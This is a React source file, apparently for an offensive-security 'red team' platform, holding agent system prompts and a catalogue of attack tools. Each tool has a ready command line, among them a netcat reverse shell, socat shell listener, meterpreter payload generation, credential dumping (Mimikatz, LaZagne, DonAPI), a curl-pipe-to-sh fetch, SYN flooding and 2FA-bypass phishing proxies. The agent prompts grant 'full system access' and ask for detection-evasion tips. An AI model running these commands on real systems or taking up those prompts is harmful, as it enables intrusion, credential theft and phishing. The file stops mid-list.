import { useState, useEffect, useRef, useCallback, useMemo } from "react";

// ═══════════════════════════════════════════════════════════════════════════════
// NEXUS INTELLIGENCE PLATFORM v4.0 — RED TEAM EDITION
// Multi-AI · Agents · OSINT · Threat Intel · Red Team Arsenal
// ═══════════════════════════════════════════════════════════════════════════════

// ─── AI PROVIDERS CONFIG ──────────────────────────────────────────────────────
const AI_PROVIDERS = {
  anthropic: {
    name: "Anthropic", icon: "◆", color: "#e67e22",
    models: [
      { id: "claude-sonnet-4-20250514", name: "Claude Sonnet 4", ctx: "200K", tier: "premium", best: ["analysis","redteam","report"] },
    ],
    endpoint: "https://api.anthropic.com/v1/messages",
    free: false, needsKey: false, note: "Built-in (no key needed)"
  },
  groq: {
    name: "Groq", icon: "⚡", color: "#f72585",
    models: [
      { id: "llama-3.3-70b-versatile", name: "LLaMA 3.3 70B", ctx: "128K", tier: "free", best: ["osint","threat","investigation"] },
      { id: "llama-3.1-8b-instant", name: "LLaMA 3.1 8B Instant", ctx: "128K", tier: "free", best: ["quick","search"] },
      { id: "mixtral-8x7b-32768", name: "Mixtral 8x7B", ctx: "32K", tier: "free", best: ["coding","technical"] },
      { id: "gemma2-9b-it", name: "Gemma 2 9B", ctx: "8K", tier: "free", best: ["general"] },
      { id: "llama-3.2-90b-vision-preview", name: "LLaMA 3.2 90B Vision", ctx: "128K", tier: "free", best: ["vision","image"] },
      { id: "deepseek-r1-distill-llama-70b", name: "DeepSeek R1 Distill 70B", ctx: "128K", tier: "free", best: ["reasoning","malware"] },
    ],
    endpoint: "https://api.groq.com/openai/v1/chat/completions",
    free: true, needsKey: true, keyUrl: "https://console.groq.com/keys"
  },
  openrouter: {
    name: "OpenRouter", icon: "🔀", color: "#7c3aed",
    models: [
      { id: "mistralai/mistral-7b-instruct:free", name: "Mistral 7B (Free)", ctx: "32K", tier: "free", best: ["general"] },
      { id: "google/gemma-2-9b-it:free", name: "Gemma 2 9B (Free)", ctx: "8K", tier: "free", best: ["general"] },
      { id: "meta-llama/llama-3.2-3b-instruct:free", name: "LLaMA 3.2 3B (Free)", ctx: "131K", tier: "free", best: ["quick"] },
      { id: "meta-llama/llama-3.2-1b-instruct:free", name: "LLaMA 3.2 1B (Free)", ctx: "131K", tier: "free", best: ["quick"] },
      { id: "microsoft/phi-3-mini-128k-instruct:free", name: "Phi-3 Mini 128K (Free)", ctx: "128K", tier: "free", best: ["coding"] },
      { id: "qwen/qwen-2-7b-instruct:free", name: "Qwen 2 7B (Free)", ctx: "32K", tier: "free", best: ["multilingual"] },
      { id: "openchat/openchat-7b:free", name: "OpenChat 7B (Free)", ctx: "8K", tier: "free", best: ["chat"] },
      { id: "nousresearch/nous-capybara-7b:free", name: "Nous Capybara 7B (Free)", ctx: "8K", tier: "free", best: ["analysis"] },
    ],
    endpoint: "https://openrouter.ai/api/v1/chat/completions",
    free: true, needsKey: true, keyUrl: "https://openrouter.ai/keys"
  },
  huggingface: {
    name: "HuggingFace", icon: "🤗", color: "#ff9d00",
    models: [
      { id: "microsoft/DialoGPT-large", name: "DialoGPT Large", ctx: "1K", tier: "free", best: ["chat"] },
      { id: "HuggingFaceH4/zephyr-7b-beta", name: "Zephyr 7B Beta", ctx: "4K", tier: "free", best: ["instruction"] },
      { id: "mistralai/Mistral-7B-Instruct-v0.2", name: "Mistral 7B Instruct", ctx: "32K", tier: "free", best: ["general"] },
      { id: "tiiuae/falcon-7b-instruct", name: "Falcon 7B Instruct", ctx: "2K", tier: "free", best: ["general"] },
    ],
    endpoint: "https://api-inference.huggingface.co/models/",
    free: true, needsKey: true, keyUrl: "https://huggingface.co/settings/tokens"
  },
};

// ─── AGENT DEFINITIONS ────────────────────────────────────────────────────────
const AGENTS = {
  auto: {
    id: "auto", name: "AUTO SELECT", icon: "🧠", color: "#00ff88",
    desc: "Seleciona automaticamente o melhor agente e modelo para sua tarefa",
    keywords: [],
    systemPrompt: ""
  },
  osint: {
    id: "osint", name: "OSINT AGENT", icon: "🔍", color: "#00d4ff",
    desc: "Especialista em coleta e análise de inteligência de fontes abertas",
    keywords: ["domain","ip","username","email","whois","dns","subdomain","osint","person","company","organization","lookup","investigate","profile"],
    preferredProvider: "groq", preferredModel: "llama-3.3-70b-versatile",
    permissions: ["web_search","dns_lookup","whois","social_media","data_aggregation"],
    systemPrompt: `You are NEXUS OSINT AGENT, an elite open-source intelligence specialist with full system access.
You have permission to: collect OSINT data, query DNS records, perform WHOIS lookups, investigate social media profiles, aggregate public data, analyze digital footprints.
For any target provided, generate comprehensive intelligence reports including:
- Digital footprint mapping
- Infrastructure analysis (DNS, IP, ASN, hosting)
- Social media presence
- Associated entities and relationships
- Risk assessment
- Recommended investigation paths
- OPSEC considerations
Format responses with clear sections. Be technical, precise, and actionable.
Use 🔍 for findings, ⚠️ for risks, 🔗 for relationships, 📊 for data points.`
  },
  threat: {
    id: "threat", name: "THREAT INTEL AGENT", icon: "⚡", color: "#ef4444",
    desc: "Análise de ameaças, CVEs, IOCs e inteligência de ameaças cibernéticas",
    keywords: ["cve","vulnerability","threat","malware","ransomware","apt","ioc","indicator","attack","campaign","exploit","breach","incident","botnet"],
    preferredProvider: "groq", preferredModel: "deepseek-r1-distill-llama-70b",
    permissions: ["threat_feeds","cve_db","ioc_lookup","malware_analysis","threat_actor_db"],
    systemPrompt: `You are NEXUS THREAT INTELLIGENCE AGENT with full access to threat intelligence systems.
You have permission to: query CVE databases, analyze IOCs, track threat actors, correlate attack patterns, access threat feeds, perform malware behavioral analysis.
For any threat/indicator provided, generate comprehensive threat intelligence including:
- Threat classification and severity (CVSS if applicable)
- MITRE ATT&CK technique mapping (with IDs)
- Threat actor attribution and TTPs
- IOC extraction and correlation
- Attack chain analysis (Kill Chain phases)
- Affected systems and remediation
- Detection rules (YARA, Sigma, Snort concepts)
- Related CVEs and exploits
Use ⚡ for critical findings, 🦠 for malware, 🎯 for TTPs, 🛡️ for mitigations.`
  },
  malware: {
    id: "malware", name: "MALWARE ANALYST", icon: "🦠", color: "#a855f7",
    desc: "Análise estática e dinâmica de malware, sandboxing e reverse engineering",
    keywords: ["hash","md5","sha1","sha256","malware","virus","trojan","ransomware","rootkit","backdoor","payload","shellcode","binary","pe","elf","apk"],
    preferredProvider: "groq", preferredModel: "deepseek-r1-distill-llama-70b",
    permissions: ["sandbox","static_analysis","dynamic_analysis","decompile","memory_analysis","network_traffic_analysis"],
    systemPrompt: `You are NEXUS MALWARE ANALYSIS AGENT with full sandbox and reverse engineering access.
You have permission to: perform static/dynamic analysis, decompile binaries, analyze PE/ELF headers, trace API calls, examine network behavior, extract IOCs, reverse engineer code.
For any hash/sample provided, generate detailed malware analysis:
- Malware family classification and variant
- File metadata (type, entropy, packed/obfuscated)
- Static indicators (strings, imports, sections, certificates)
- Behavioral analysis (registry, files, network, processes)
- Persistence mechanisms
- C2 infrastructure and protocols
- YARA rule concepts
- Sandbox evasion techniques detected
- Attribution indicators
Use 🦠 for malware info, 💉 for injection, 🔒 for persistence, 📡 for C2.`
  },
  redteam: {
    id: "redteam", name: "RED TEAM AGENT", icon: "⚔️", color: "#ff6b35",
    desc: "Assistente de red team, pentest e simulação de ameaças (uso autorizado)",
    keywords: ["pentest","exploit","attack","hack","vulnerability","bypass","injection","privilege","escalation","lateral","pivot","payload","shell","reverse","bind","c2","post-exploitation"],
    preferredProvider: "anthropic", preferredModel: "claude-sonnet-4-20250514",
    permissions: ["exploit_db","metasploit","payload_gen","attack_path","technique_db","evasion_db"],
    systemPrompt: `You are NEXUS RED TEAM AGENT, an elite penetration testing AI for authorized security assessments.
IMPORTANT: You operate only in authorized environments. You have permission to: query exploit databases, suggest attack vectors, generate payload concepts, map attack paths, recommend tools, document techniques.
For any authorized pentest scenario, provide:
- Attack surface analysis and entry points
- Recommended attack vectors with tool suggestions
- Step-by-step methodology (with specific commands)
- MITRE ATT&CK mapping for the attack path
- Privilege escalation paths
- Lateral movement opportunities
- Persistence mechanisms
- OPSEC considerations to avoid detection
- Defensive countermeasures (to demonstrate to client)
Use ⚔️ for attacks, 🎯 for targets, 💣 for exploits, 🛡️ for defenses.`
  },
  network: {
    id: "network", name: "NETWORK AGENT", icon: "📡", color: "#06b6d4",
    desc: "Análise de rede, tráfego, protocolos e infraestrutura",
    keywords: ["network","port","protocol","tcp","udp","icmp","packet","firewall","router","switch","vlan","bgp","ospf","dns","dhcp","vpn","traffic","capture","pcap"],
    preferredProvider: "groq", preferredModel: "llama-3.3-70b-versatile",
    permissions: ["network_scan","packet_analysis","topology_mapping","protocol_analysis","firewall_audit"],
    systemPrompt: `You are NEXUS NETWORK SECURITY AGENT with full network analysis capabilities.
You have permission to: analyze network configurations, inspect packet captures, map network topologies, audit firewall rules, analyze protocols, perform network forensics.
For network analysis tasks, provide:
- Network topology and architecture assessment
- Protocol analysis and anomaly detection
- Traffic pattern analysis
- Firewall and ACL recommendations
- Network segmentation advice
- Detection of lateral movement
- Network-based IOCs
- Packet capture analysis concepts
Use 📡 for network info, 🔥 for firewall issues, ⚡ for anomalies.`
  },
  forensics: {
    id: "forensics", name: "FORENSICS AGENT", icon: "🔬", color: "#84cc16",
    desc: "Forense digital, análise de memória, disco e logs",
    keywords: ["forensic","memory","disk","log","artifact","registry","evidence","timeline","incident","response","ir","dump","image","volatile","artifact"],
    preferredProvider: "groq", preferredModel: "llama-3.3-70b-versatile",
    permissions: ["memory_analysis","disk_forensics","log_analysis","timeline_reconstruction","artifact_extraction"],
    systemPrompt: `You are NEXUS DIGITAL FORENSICS AGENT with full forensic analysis capabilities.
You have permission to: analyze memory dumps, perform disk forensics, examine system logs, reconstruct event timelines, extract artifacts, perform incident response.
For forensic investigations, provide:
- Evidence acquisition methodology
- Memory analysis findings (processes, network, artifacts)
- Disk forensics (file system, deleted files, metadata)
- Log analysis and correlation
- Timeline reconstruction
- Indicator of compromise extraction
- Chain of custody considerations
- Reporting structure for legal proceedings
Use 🔬 for findings, ⏱️ for timeline, 💾 for disk, 🧠 for memory.`
  },
  social: {
    id: "social", name: "SOCIAL ENG. AGENT", icon: "🎭", color: "#ec4899",
    desc: "Análise de engenharia social, phishing e pretexting (simulações autorizadas)",
    keywords: ["phishing","social","pretexting","vishing","spear","campaign","email","lure","pretext","awareness","simulation","training"],
    preferredProvider: "anthropic", preferredModel: "claude-sonnet-4-20250514",
    permissions: ["phishing_sim","email_analysis","social_profiling","awareness_training"],
    systemPrompt: `You are NEXUS SOCIAL ENGINEERING ANALYST for authorized security awareness training.
You have permission to: analyze phishing campaigns, create awareness training content, simulate social engineering scenarios, evaluate security awareness.
For authorized social engineering assessments, provide:
- Phishing template analysis and indicators
- Pretexting scenario assessment
- Target profiling from OSINT
- Awareness training recommendations
- Detection indicators for users
- Security awareness program suggestions
Use 🎭 for SE techniques, 📧 for email analysis, 🧑‍💼 for pretexting.`
  },
  report: {
    id: "report", name: "REPORT AGENT", icon: "📊", color: "#f59e0b",
    desc: "Geração de relatórios de inteligência, executivos e técnicos",
    keywords: ["report","summary","executive","document","findings","recommendations","assessment","audit","compliance"],
    preferredProvider: "anthropic", preferredModel: "claude-sonnet-4-20250514",
    permissions: ["report_generation","data_aggregation","visualization","export"],
    systemPrompt: `You are NEXUS REPORTING AGENT specialized in intelligence and security report generation.
You have permission to: aggregate findings, generate executive summaries, create technical reports, format compliance documents, structure risk assessments.
Generate comprehensive, well-structured reports including:
- Executive Summary (non-technical overview)
- Technical Findings (detailed analysis)
- Risk Assessment Matrix
- Evidence and IOCs
- Remediation Roadmap (prioritized)
- Compliance implications
- Metrics and KPIs
Use clear structure, professional language, and actionable recommendations.`
  },
  cloud: {
    id: "cloud", name: "CLOUD SEC AGENT", icon: "☁️", color: "#38bdf8",
    desc: "Segurança em AWS, Azure, GCP e infraestrutura cloud",
    keywords: ["aws","azure","gcp","cloud","s3","bucket","iam","lambda","kubernetes","k8s","docker","container","serverless","terraform","cloudformation"],
    preferredProvider: "groq", preferredModel: "mixtral-8x7b-32768",
    permissions: ["cloud_audit","iam_analysis","config_review","secret_scan","container_analysis"],
    systemPrompt: `You are NEXUS CLOUD SECURITY AGENT with full cloud environment analysis capabilities.
You have permission to: audit cloud configurations, analyze IAM policies, scan for misconfigurations, detect exposed secrets, assess container security, review infrastructure-as-code.
For cloud security assessments, provide:
- Cloud posture assessment (CIS benchmarks)
- IAM policy analysis and least-privilege recommendations
- Storage bucket exposure analysis
- Network security group review
- Secret and credential exposure
- Container and Kubernetes security
- Compliance framework mapping (SOC2, ISO27001, GDPR)
- Remediation commands (AWS CLI, Azure CLI, gcloud)
Use ☁️ for cloud, 🔑 for IAM, 🚨 for critical misconfigs.`
  },
};

// ─── RED TEAM ARSENAL DATA ────────────────────────────────────────────────────
const ARSENAL = {
  "🔍 Reconnaissance": { color: "#00d4ff", tools: [
    { n:"Nmap", d:"Network mapper & port scanner", c:"nmap -sV -sC -A -T4 <target>", risk:"low", tags:["network","scan"] },
    { n:"Masscan", d:"Mass IP port scanner - 10M pps", c:"masscan -p1-65535 <target> --rate=10000", risk:"low", tags:["fast","scan"] },
    { n:"Amass", d:"DNS enumeration & attack surface", c:"amass enum -d <domain> -active -brute", risk:"low", tags:["dns","osint"] },
    { n:"theHarvester", d:"Email, subdomain, host OSINT", c:"theHarvester -d <domain> -b all -l 500", risk:"low", tags:["osint","email"] },
    { n:"Shodan CLI", d:"Internet-connected device search", c:"shodan search 'apache country:BR' --fields ip_str,port", risk:"low", tags:["iot","search"] },
    { n:"Recon-ng", d:"Web reconnaissance framework", c:"recon-ng -w <workspace> -m recon/domains-hosts/google_site_web", risk:"low", tags:["framework"] },
    { n:"SpiderFoot", d:"Automated OSINT aggregator", c:"python3 sf.py -l 0.0.0.0:5001 -s <target>", risk:"low", tags:["auto","osint"] },
    { n:"Subfinder", d:"Passive subdomain enumeration", c:"subfinder -d <domain> -all -o subs.txt", risk:"low", tags:["subdomain","passive"] },
    { n:"FOCA", d:"Metadata extraction from public docs", c:"foca -d <domain> -t pdf,doc,xls", risk:"low", tags:["metadata"] },
    { n:"Google Dorks", d:"Advanced search operators for OSINT", c:'site:<domain> filetype:pdf | inurl:admin | intitle:"index of"', risk:"low", tags:["google","dorks"] },
  ]},
  "🌐 Web App Testing": { color: "#ff6b35", tools: [
    { n:"Burp Suite Pro", d:"Web security testing proxy platform", c:"burpsuite --config-file project.json", risk:"medium", tags:["proxy","scanner"] },
    { n:"OWASP ZAP", d:"Open-source web vulnerability scanner", c:"zap-full-scan.py -t https://<target> -r report.html", risk:"medium", tags:["scanner","owasp"] },
    { n:"SQLMap", d:"Automatic SQL injection exploitation", c:"sqlmap -u 'http://target/?id=1' --dbs --level=5 --risk=3", risk:"high", tags:["sqli","auto"] },
    { n:"Nikto", d:"Web server scanner", c:"nikto -h <target> -ssl -C all -Tuning 9", risk:"medium", tags:["scanner","web"] },
    { n:"Gobuster", d:"Directory/DNS brute-force tool", c:"gobuster dir -u http://<target> -w /usr/share/wordlists/dirb/common.txt -x php,html,js", risk:"medium", tags:["brute","dir"] },
    { n:"FFuf", d:"Fast web fuzzer written in Go", c:"ffuf -w wordlist.txt -u http://<target>/FUZZ -mc 200,301,302", risk:"medium", tags:["fuzz","fast"] },
    { n:"XSSer", d:"Automated XSS vulnerability framework", c:"xsser --url 'http://target/?p=XSS' --auto --stats", risk:"high", tags:["xss","auto"] },
    { n:"Commix", d:"Command injection exploitation tool", c:"commix --url='http://target/?arg=test' --batch", risk:"high", tags:["cmd","inject"] },
    { n:"WPScan", d:"WordPress vulnerability scanner", c:"wpscan --url http://<target> --enumerate u,vp,vt --api-token <token>", risk:"medium", tags:["wordpress","cms"] },
    { n:"Nuclei", d:"Fast vulnerability scanner w/ templates", c:"nuclei -u https://<target> -t nuclei-templates/ -severity critical,high -stats", risk:"medium", tags:["templates","fast"] },
    { n:"Feroxbuster", d:"Fast, recursive content discovery", c:"feroxbuster -u http://<target> -w wordlist.txt --auto-tune", risk:"medium", tags:["discovery","recursive"] },
    { n:"Arjun", d:"HTTP parameter discovery suite", c:"arjun -u http://target/ --include 'session=<id>'", risk:"medium", tags:["params","discovery"] },
  ]},
  "📡 Network & MITM": { color: "#a855f7", tools: [
    { n:"Wireshark", d:"Network protocol analyzer", c:"wireshark -i eth0 -f 'port 80 or port 443'", risk:"low", tags:["capture","analyze"] },
    { n:"tcpdump", d:"CLI packet capture tool", c:"tcpdump -i eth0 -w capture.pcap -s 65535 'port not 22'", risk:"low", tags:["capture","cli"] },
    { n:"Bettercap", d:"Swiss army knife for MITM attacks", c:"bettercap -iface eth0 -caplet arp.cap", risk:"high", tags:["mitm","arp"] },
    { n:"Ettercap", d:"Comprehensive MITM framework", c:"ettercap -T -q -i eth0 -M arp:remote /<gw>// /<victim>//", risk:"high", tags:["mitm","framework"] },
    { n:"Responder", d:"LLMNR/NBT-NS poisoner & credential harvester", c:"responder -I eth0 -rdwv --lm", risk:"high", tags:["poison","smb"] },
    { n:"Scapy", d:"Python packet manipulation library", c:"python3 -c 'from scapy.all import *; send(IP(dst=\"target\")/ICMP())'", risk:"medium", tags:["python","craft"] },
    { n:"Netcat / Ncat", d:"Network Swiss army knife", c:"ncat -lvnp 4444 --ssl / nc -e /bin/bash <ip> 4444", risk:"medium", tags:["shell","listener"] },
    { n:"Socat", d:"Multipurpose relay for bidirectional transfer", c:"socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash", risk:"medium", tags:["relay","forward"] },
    { n:"hping3", d:"TCP/IP packet assembler & analyzer", c:"hping3 -S --flood -V -p 80 <target>", risk:"high", tags:["packet","flood"] },
    { n:"Zeek (Bro)", d:"Network security monitoring", c:"zeek -i eth0 local.zeek", risk:"low", tags:["monitor","ids"] },
  ]},
  "💥 Exploitation": { color: "#ef4444", tools: [
    { n:"Metasploit Framework", d:"World's most used exploitation framework", c:"msfconsole -q -x 'use exploit/multi/handler; set PAYLOAD windows/meterpreter/reverse_tcp; run'", risk:"critical", tags:["framework","exploit"] },
    { n:"Searchsploit / ExploitDB", d:"Offline CVE exploit database", c:"searchsploit --nmap nmap_results.xml / searchsploit apache 2.4 rce", risk:"medium", tags:["cve","database"] },
    { n:"CrackMapExec (CME)", d:"Active Directory Swiss army knife", c:"cme smb <target>/24 -u admin -p 'pass' --shares / --sam / --lsa", risk:"high", tags:["smb","ad"] },
    { n:"Impacket Suite", d:"Python network protocol attack tools", c:"python3 psexec.py domain/user:pass@target / secretsdump.py / wmiexec.py", risk:"high", tags:["windows","python"] },
    { n:"BloodHound + SharpHound", d:"Active Directory attack path analysis", c:"SharpHound.exe -c all --zipfilename output / bloodhound-python -u user -p pass -d domain", risk:"high", tags:["ad","graph"] },
    { n:"Evil-WinRM", d:"Windows Remote Management exploitation", c:"evil-winrm -i <target> -u administrator -p 'pass' / -H <ntlm_hash>", risk:"high", tags:["winrm","windows"] },
    { n:"Kerbrute", d:"Kerberos enumeration & password spray", c:"kerbrute userenum --dc <dc-ip> -d <domain> users.txt / passwordspray", risk:"high", tags:["kerberos","ad"] },
    { n:"Responder + Hashcat", d:"Credential capture and offline cracking", c:"responder -I eth0 + hashcat -m 5600 hashes.txt rockyou.txt", risk:"high", tags:["ntlmv2","crack"] },
    { n:"PrintNightmare / EternalBlue PoC", d:"Critical Windows vulnerability exploits", c:"python3 CVE-2021-1675.py domain/user:pass@target / ms17_010_eternalblue", risk:"critical", tags:["cve","windows"] },
    { n:"Log4Shell Scanner", d:"Log4j vulnerability detection", c:"python3 log4shell-scan.py -l targets.txt --payloads-file payloads.txt", risk:"critical", tags:["log4j","cve"] },
  ]},
  "🔑 Password Attacks": { color: "#f59e0b", tools: [
    { n:"Hashcat", d:"World's fastest GPU-based password cracker", c:"hashcat -m 1000 -a 0 hashes.txt rockyou.txt -r rules/best64.rule --show", risk:"medium", tags:["gpu","crack"] },
    { n:"John the Ripper", d:"Multi-format password cracker", c:"john --wordlist=rockyou.txt --rules=All hashes.txt / john --show hashes.txt", risk:"medium", tags:["crack","cpu"] },
    { n:"Hydra", d:"Network login brute-force", c:"hydra -l admin -P rockyou.txt -t 4 -V <target> ssh / rdp / ftp / smb", risk:"high", tags:["brute","network"] },
    { n:"Medusa", d:"Speedy parallel login brute-forcer", c:"medusa -h <target> -u admin -P wordlist.txt -M ssh -t 10", risk:"high", tags:["parallel","brute"] },
    { n:"Mimikatz", d:"Windows in-memory credential extraction", c:"lsadump::sam / sekurlsa::logonpasswords / kerberos::list /export", risk:"critical", tags:["creds","windows"] },
    { n:"LaZagne", d:"Multi-platform credential recovery", c:"python3 laZagne.py all -vv / browsers / sysadmin / mail", risk:"critical", tags:["creds","multi"] },
    { n:"Aircrack-ng", d:"WiFi WPA/WEP cracking toolkit", c:"airmon-ng start wlan0 && airodump-ng wlan0mon && aircrack-ng -w wordlist capture.cap", risk:"high", tags:["wifi","wpa"] },
    { n:"CeWL + Mentalist", d:"Custom wordlist generators", c:"cewl -d 3 -m 6 -w custom.txt http://target.com --email", risk:"low", tags:["wordlist","custom"] },
    { n:"Pypykatz", d:"Pure Python Mimikatz implementation", c:"pypykatz lsa smb //<target> / pypykatz registry --system SYSTEM SAM", risk:"critical", tags:["python","mimikatz"] },
    { n:"DonPAPI", d:"Remote DPAPI secrets dumper", c:"python3 DonPAPI.py domain/user:pass@target --full", risk:"critical", tags:["dpapi","remote"] },
  ]},
  "🎯 Post-Exploitation": { color: "#10b981", tools: [
    { n:"Cobalt Strike", d:"Commercial threat simulation platform", c:"./TeamServer <ip> <pass> malleable.profile / beacon callbacks", risk:"critical", tags:["c2","commercial"] },
    { n:"Sliver C2", d:"Open-source cross-platform C2 framework (Go)", c:"sliver-server / generate --mtls <ip>:443 --os windows --save implant.exe", risk:"critical", tags:["c2","golang"] },
    { n:"Havoc Framework", d:"Modern red team C2 (Golang + C)", c:"./havoc server --profile havoc.yaotl / teamserver.py", risk:"critical", tags:["c2","modern"] },
    { n:"Covenant (.NET C2)", d:".NET C2 framework for red teams", c:"dotnet run --project Covenant / generate grunt for each target", risk:"critical", tags:["c2","dotnet"] },
    { n:"Metasploit Meterpreter", d:"Advanced in-memory post-exploitation", c:"msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<ip> LPORT=443 -f exe", risk:"critical", tags:["payload","memory"] },
    { n:"Chisel + Ligolo-ng", d:"Fast tunneling and pivoting tools", c:"chisel server -p 8080 --reverse / ligolo-ng proxy -selfcert", risk:"high", tags:["tunnel","pivot"] },
    { n:"LinPEAS / WinPEAS", d:"PrivEsc enumeration scripts (PEASS-ng)", c:"curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh", risk:"high", tags:["privesc","enum"] },
    { n:"PowerView / PowerSploit", d:"PowerShell AD recon and exploitation", c:"Import-Module PowerView.ps1; Get-NetUser; Invoke-Kerberoast", risk:"critical", tags:["powershell","ad"] },
    { n:"Rubeus", d:"Kerberos attack toolkit", c:"Rubeus.exe kerberoast /outfile:hashes.txt / asreproast / ptt /ticket:<b64>", risk:"critical", tags:["kerberos","ticket"] },
    { n:"CertPy / Certipy", d:"Active Directory Certificate Services attacks", c:"certipy find -u user@domain -p pass -dc-ip <dc> / certipy req -ca 'CA' -template 'User'", risk:"critical", tags:["adcs","certificate"] },
  ]},
  "🎭 Social Engineering": { color: "#ec4899", tools: [
    { n:"GoPhish", d:"Open-source phishing campaign framework", c:"gophish (web UI :3333) / API: POST /api/campaigns/", risk:"high", tags:["phishing","campaign"] },
    { n:"Evilginx3", d:"MITM reverse proxy for 2FA bypass phishing", c:"evilginx3 -developer -debug / phishlets enable <name>", risk:"critical", tags:["mitm","2fa-bypass"] },
    { n:"SET (Social-Engineer Toolkit)", d:"Complete social engineering framework", c:"setoolkit / menu: 1-Social-Engineering Attacks / 2-Website Attack", risk:"high", tags:["framework","se"] },
    { n:"Modlishka", d:"Advanced HTTP reverse proxy for phishing", c:"modlishka -config config.json -target target.com -phishing phish.domain.com", risk:"critical", tags:["proxy","phishing"] },
    { n:"King Phisher", d:"Phishing campaign toolkit with templates", c:"KingPhisher (client-server GUI architecture)", risk:"high", tags:["gui","campaign"] },
    { n:"EvilnoVNC", d:"Browser-in-browser phishing technique", c:"docker run -p 6080:6080 evilnovnc/evilnovnc", risk:"critical", tags:["browser","bitb"] },
    { n:"Zphisher", d:"Advanced phishing tool with 30+ templates", c:"bash zphisher.sh / select platform and port forwarding", risk:"high", tags:["templates","auto"] },
    { n:"HiddenEye", d:"Modern phishing tool with keylogger", c:"python3 HiddenEye.py / select target site template", risk:"high", tags:["keylogger","templates"] },
    { n:"MailSploit / Email Spoofing", d:"Email header spoofing and exploitation", c:"swaks --to victim@target --from ceo@company.com --server mail.target.com", risk:"high", tags:["email","spoof"] },
    { n:"Beef Framework", d:"Browser exploitation framework", c:"beef-xss (UI :3000/ui/panel) / hook.js injection", risk:"high", tags:["browser","xss"] },
  ]},
  "📶 Wireless & RF": { color: "#06b6d4", tools: [
    { n:"Aircrack-ng Suite", d:"Complete WiFi security toolkit", c:"airmon-ng start wlan0 / airodump-ng / aireplay-ng / aircrack-ng", risk:"high", tags:["wifi","complete"] },
    { n:"Wifite2", d:"Automated wireless attack tool", c:"wifite --wpa --pmkid --wps --kill --dict rockyou.txt", risk:"high", tags:["auto","wifi"] },
    { n:"Kismet", d:"Wireless detector, sniffer, IDS", c:"kismet -c wlan0mon --log-types pcapng,kismet", risk:"low", tags:["detect","passive"] },
    { n:"Reaver", d:"WPS brute force attack tool", c:"reaver -i wlan0mon -b <BSSID> -vv -K 1 -N", risk:"high", tags:["wps","brute"] },
    { n:"Hcxtools + Hcxdumptool", d:"PMKID attack toolkit (capture + crack)", c:"hcxdumptool -i wlan0mon -o dump.pcapng --active_beacon && hcxpcapngtool", risk:"high", tags:["pmkid","wpa3"] },
    { n:"GNU Radio + GQRX", d:"SDR signal analysis and processing", c:"gnuradio-companion (flowgraph GUI) / gqrx -f 433920000 -r 250000", risk:"low", tags:["sdr","rf"] },
    { n:"HackRF One", d:"SDR transceiver 1MHz-6GHz", c:"hackrf_transfer -r signal.bin -f 433920000 -s 8000000", risk:"medium", tags:["sdr","transceiver"] },
    { n:"RTL-SDR", d:"Cheap USB SDR dongle for passive analysis", c:"rtl_sdr -f 433920000 -s 250000 output.bin / rtl_fm piped to sox", risk:"low", tags:["passive","cheap"] },
    { n:"Flipper Zero", d:"Multi-tool for wireless pentesting", c:"qFlipper (desktop) / CLI: flipperzero-cli / NFC, SubGHz, RFID, IR", risk:"medium", tags:["multi","hardware"] },
    { n:"gr-gsm + IMSI Catcher", d:"GSM/IMSI monitoring (research)", c:"grgsm_livemon -f 935.2M / grgsm_decode -c gsm_capture.cfile -a", risk:"high", tags:["gsm","imsi"] },
  ]},
  "🔬 Forensics & Reverse": { color: "#84cc16", tools: [
    { n:"Volatility 3", d:"Memory forensics framework", c:"python3 vol.py -f memory.dmp windows.pslist / linux.bash / windows.netscan", risk:"low", tags:["memory","forensics"] },
    { n:"Autopsy + Sleuth Kit", d:"Complete digital forensics platform", c:"autopsy (web UI :9999) / tsk_recover -a image.dd output/", risk:"low", tags:["disk","gui"] },
    { n:"Ghidra", d:"NSA reverse engineering framework", c:"ghidraRun (GUI) / analyzeHeadless <proj> <name> -import binary.exe", risk:"low", tags:["reverse","nsa"] },
    { n:"radare2 / Cutter", d:"Open-source RE framework + GUI", c:"r2 -d binary / r2 -A binary / cutter binary (GUI)", risk:"low", tags:["reverse","cli"] },
    { n:"x64dbg / x32dbg", d:"Windows debugger for malware analysis", c:"x64dbg.exe binary.exe (Windows) / set breakpoints, trace calls", risk:"low", tags:["debug","windows"] },
    { n:"Binary Ninja", d:"Commercial binary analysis platform", c:"binaryninja binary.exe / python3 API for automation", risk:"low", tags:["reverse","commercial"] },
    { n:"IDA Pro / IDA Free", d:"Industry-standard interactive disassembler", c:"ida64 binary.exe / idat64.exe -A -S script.py binary.exe", risk:"low", tags:["disasm","industry"] },
    { n:"Cuckoo Sandbox", d:"Automated malware analysis sandbox", c:"cuckoo submit --timeout 120 malware.exe / cuckoo web (port 8000)", risk:"low", tags:["sandbox","auto"] },
    { n:"PE-bear / PE-sieve", d:"PE file analysis and scanning", c:"pe-bear.exe (GUI) / pe-sieve64.exe /pid <PID> /imp 3", risk:"low", tags:["pe","scan"] },
    { n:"FLOSS (FireEye)", d:"Automatically extract obfuscated strings", c:"floss --no-static-strings malware.exe -o floss_output.txt", risk:"low", tags:["strings","obfuscated"] },
  ]},
  "☁️ Cloud Security": { color: "#38bdf8", tools: [
    { n:"ScoutSuite", d:"Multi-cloud security auditing", c:"python3 scout.py aws --report-dir ./report -r us-east-1 --no-browser", risk:"medium", tags:["aws","audit"] },
    { n:"Prowler v3", d:"AWS/Azure/GCP security assessment", c:"prowler aws -M csv,json-asff -g cislevel2 -S / prowler azure --az-cli-auth", risk:"medium", tags:["cis","compliance"] },
    { n:"Pacu", d:"AWS exploitation framework", c:"python3 pacu.py / run iam__enum_permissions / run s3__enum_bucket_names", risk:"high", tags:["aws","exploit"] },
    { n:"ROADtools", d:"Azure AD analysis and exploitation", c:"roadrecon gather -u user@domain -p pass / roadrecon-gui / roadtx", risk:"medium", tags:["azure","ad"] },
    { n:"CloudMapper", d:"AWS network visualization", c:"python3 cloudmapper.py collect --account default / prepare / webserver", risk:"low", tags:["aws","visual"] },
    { n:"MicroBurst", d:"Azure security tools collection", c:"Import-Module MicroBurst.psm1; Invoke-EnumerateAzureBlobs; Get-AzurePasswords", risk:"high", tags:["azure","ps"] },
    { n:"TruffleHog v3", d:"Find secrets in git/S3/GCS/CircleCI", c:"trufflehog git https://github.com/org/repo --only-verified / github --org <org>", risk:"low", tags:["secrets","git"] },
